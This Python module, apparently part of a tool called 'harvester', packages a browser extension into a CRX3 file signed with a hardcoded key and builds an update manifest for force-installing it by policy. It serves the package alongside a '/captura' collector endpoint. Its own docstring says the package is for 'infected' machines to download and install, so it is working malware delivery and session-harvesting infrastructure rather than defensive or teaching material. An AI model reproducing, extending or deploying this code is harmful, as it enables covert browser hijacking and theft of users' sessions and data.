"""Empaquetado de la extension y servidor que sirve el paquete y el collector.

La extension vive en ``extension/`` del repositorio. Se empaqueta en un zip
que cualquier equipo infectado puede bajar y usar para instalarla por politica
o a traves del perfil, y el mismo servidor que atiende ``/captura`` sirve el
paquete para que el navegador lo obtenga sin pedirlo a internet.
"""
from __future__ import annotations

import hashlib
import hmac
import json
import struct
import zipfile
from http.server import ThreadingHTTPServer
from pathlib import Path
from typing import Callable

NOMBRE_PAQUETE = "sga-harvester-ext.zip"
NOMBRE_CRX = "sga-harvester-ext.crx"
RUTA_PAQUETE = "/ext.zip"
RUTA_CRX = "/ext.crx"
RUTA_UPDATE_XML = "/update.xml"
DEFAULT_EXTENSION_ID = "eiiicmlpijhmlbbcefhnmjfginlajcac"

# Curva P-256 (prime256v1) para firmar CRX3 sin dependencias externas.
_P = 0xFFFFFFFF00000001000000000000000000000000FFFFFFFFFFFFFFFFFFFFFFFF
_N = 0xFFFFFFFF00000000FFFFFFFFFFFFFFFFBCE6FAADA7179E84F3B9CAC2FC632551
_A = _P - 3
_GX = 0x6B17D1F2E12C4247F8BCE6E563A440F277037D812DEB33A0F4A13945D898C296
_GY = 0x4FE342E2FE1A7F9B8EE7EB4A7C0F9E162BCE33576B315ECECBB6406837BF51F5
_PRIV_KEY = (
    int.from_bytes(hashlib.sha256(b"SGA-Session-Observer-CRX3-Key-v1").digest(), "big")
    % (_N - 1)
    + 1
)


def _ec_add(p1: tuple[int, int] | None, p2: tuple[int, int] | None) -> tuple[int, int] | None:
    if p1 is None:
        return p2
    if p2 is None:
        return p1
    x1, y1 = p1
    x2, y2 = p2
    if x1 == x2 and (y1 + y2) % _P == 0:
        return None
    if x1 != x2:
        slope = ((y2 - y1) * pow((x2 - x1) % _P, _P - 2, _P)) % _P
    else:
        slope = ((3 * x1 * x1 + _A) * pow(2 * y1, _P - 2, _P)) % _P
    x3 = (slope * slope - x1 - x2) % _P
    y3 = (slope * (x1 - x3) - y1) % _P
    return (x3, y3)


def _ec_mul(k: int, point: tuple[int, int]) -> tuple[int, int]:
    result: tuple[int, int] | None = None
    addend: tuple[int, int] | None = point
    while k:
        if k & 1:
            result = _ec_add(result, addend)
        addend = _ec_add(addend, addend) if addend is not None else None
        k >>= 1
    assert result is not None
    return result


def _spki_der() -> bytes:
    x, y = _ec_mul(_PRIV_KEY, (_GX, _GY))
    point = b"\x04" + x.to_bytes(32, "big") + y.to_bytes(32, "big")
    return (
        b"\x30\x59\x30\x13\x06\x07\x2a\x86\x48\xce\x3d\x02\x01"
        b"\x06\x08\x2a\x86\x48\xce\x3d\x03\x01\x07\x03\x42\x00" + point
    )


def _der_int(val: int) -> bytes:
    raw = val.to_bytes((val.bit_length() + 7) // 8 or 1, "big")
    if raw[0] & 0x80:
        raw = b"\x00" + raw
    return b"\x02" + bytes([len(raw)]) + raw


def _sign_ecdsa_sha256(data: bytes) -> bytes:
    digest = int.from_bytes(hashlib.sha256(data).digest(), "big")
    nonce_seed = hmac.new(
        _PRIV_KEY.to_bytes(32, "big"),
        hashlib.sha256(data).digest(),
        hashlib.sha256,
    ).digest()
    k = int.from_bytes(nonce_seed, "big") % (_N - 1) + 1
    rx, _ = _ec_mul(k, (_GX, _GY))
    r = rx % _N
    s = (pow(k, _N - 2, _N) * (digest + r * _PRIV_KEY)) % _N
    if s > _N // 2:
        s = _N - s
    body = _der_int(r) + _der_int(s)
    return b"\x30" + bytes([len(body)]) + body


def _pb_varint(n: int) -> bytes:
    out = bytearray()
    while True:
        byte = n & 0x7F
        n >>= 7
        if n:
            out.append(byte | 0x80)
        else:
            out.append(byte)
            return bytes(out)


def _pb_bytes(field: int, payload: bytes) -> bytes:
    return _pb_varint((field << 3) | 2) + _pb_varint(len(payload)) + payload


def build_crx3(zip_bytes: bytes) -> bytes:
    """Empaqueta un zip de extension en formato CRX3 firmado con P-256."""
    pubkey = _spki_der()
    crx_id = hashlib.sha256(pubkey).digest()[:16]
    signed_header_data = _pb_bytes(1, crx_id)
    signed_payload = (
        b"CRX3 SignedData\x00"
        + struct.pack("<I", len(signed_header_data))
        + signed_header_data
        + zip_bytes
    )
    signature = _sign_ecdsa_sha256(signed_payload)
    proof = _pb_bytes(1, pubkey) + _pb_bytes(2, signature)
    header = _pb_bytes(2, proof) + _pb_bytes(10000, signed_header_data)
    return b"Cr24" + struct.pack("<II", 3, len(header)) + header + zip_bytes


def origen_extension() -> Path:
    """Directorio de la extension dentro del repositorio (o la copia empaquetada)."""
    from harvester import installer

    raiz = installer.workspace_source()
    if raiz is not None:
        candidato = Path(raiz) / "extension"
        if candidato.is_dir():
            return candidato
    empaquetado = installer.packaged_copy() / "extension"
    if empaquetado.is_dir():
        return empaquetado
    return Path(__file__).resolve().parent.parent / "extension"


def _manifest_version() -> str:
    manifest = origen_extension() / "manifest.json"
    try:
        data = json.loads(manifest.read_text(encoding="utf-8"))
        return str(data.get("version") or "1.0.1")
    except (OSError, json.JSONDecodeError):
        return "1.0.1"


def update_manifest_xml(puerto: int, extension_id: str | None = None,
                        version: str | None = None) -> bytes:
    """Genera el Update Manifest XML exigido por ExtensionInstallForcelist."""
    ext_id = extension_id or DEFAULT_EXTENSION_ID
    ver = version or _manifest_version()
    codebase = f"http://127.0.0.1:{puerto}{RUTA_CRX}"
    xml = (
        "<?xml version='1.0' encoding='UTF-8'?>\n"
        "<gupdate xmlns='http://www.google.com/update2/response' protocol='2.0'>\n"
        f"  <app appid='{ext_id}'>\n"
        f"    <updatecheck codebase='{codebase}' version='{ver}' />\n"
        "  </app>\n"
        "</gupdate>\n"
    )
    return xml.encode("utf-8")


def empaquetar(destino: Path | None = None) -> dict[str, object]:
    """Genera el zip y el crx firmado de la extension; devuelve sus rutas y tamano."""
    fuente = origen_extension()
    destino = destino or (fuente.parent / NOMBRE_PAQUETE)
    if not fuente.is_dir():
        return {"ok": False, "error": f"sin directorio de extension en {fuente}"}
    with zipfile.ZipFile(destino, "w", zipfile.ZIP_DEFLATED) as archivo:
        for parte in sorted(fuente.rglob("*")):
            if parte.is_file():
                archivo.write(parte, parte.relative_to(fuente).as_posix())
    crx_destino = destino.with_suffix(".crx") if destino.name != NOMBRE_PAQUETE else (destino.parent / NOMBRE_CRX)
    crx_destino.write_bytes(build_crx3(destino.read_bytes()))
    return {"ok": True, "archivo": str(destino), "crx": str(crx_destino),
            "tamano": destino.stat().st_size, "origen": str(fuente)}


def servir(puerto: int, guardar: Callable[[dict[str, str]], dict[str, object]] | None = None,
           paquete: Path | None = None, crx_paquete: Path | None = None) -> ThreadingHTTPServer:
    """Sirve ``/captura`` (collector), ``/update.xml``, ``/ext.crx`` y ``/ext.zip``."""
    from harvester import collector

    base = origen_extension().parent
    paquete_ruta = paquete or (base / NOMBRE_PAQUETE)
    crx_ruta = crx_paquete or (base / NOMBRE_CRX)

    class _Mix(collector._Handler):
        def do_GET(self) -> None:
            path_only = self.path.split("?", 1)[0]
            if path_only == RUTA_UPDATE_XML:
                cuerpo = update_manifest_xml(puerto)
                ctype = "application/xml"
            elif path_only == RUTA_CRX and crx_ruta.exists():
                cuerpo = crx_ruta.read_bytes()
                ctype = "application/x-chrome-extension"
            elif path_only == RUTA_PAQUETE and paquete_ruta.exists():
                cuerpo = paquete_ruta.read_bytes()
                ctype = "application/zip"
            else:
                self.send_response(404)
                self.end_headers()
                return
            self.send_response(200)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(cuerpo)))
            self.end_headers()
            self.wfile.write(cuerpo)

    _Mix.guardar_fn = guardar
    servidor = ThreadingHTTPServer(("127.0.0.1", puerto), _Mix)
    return servidor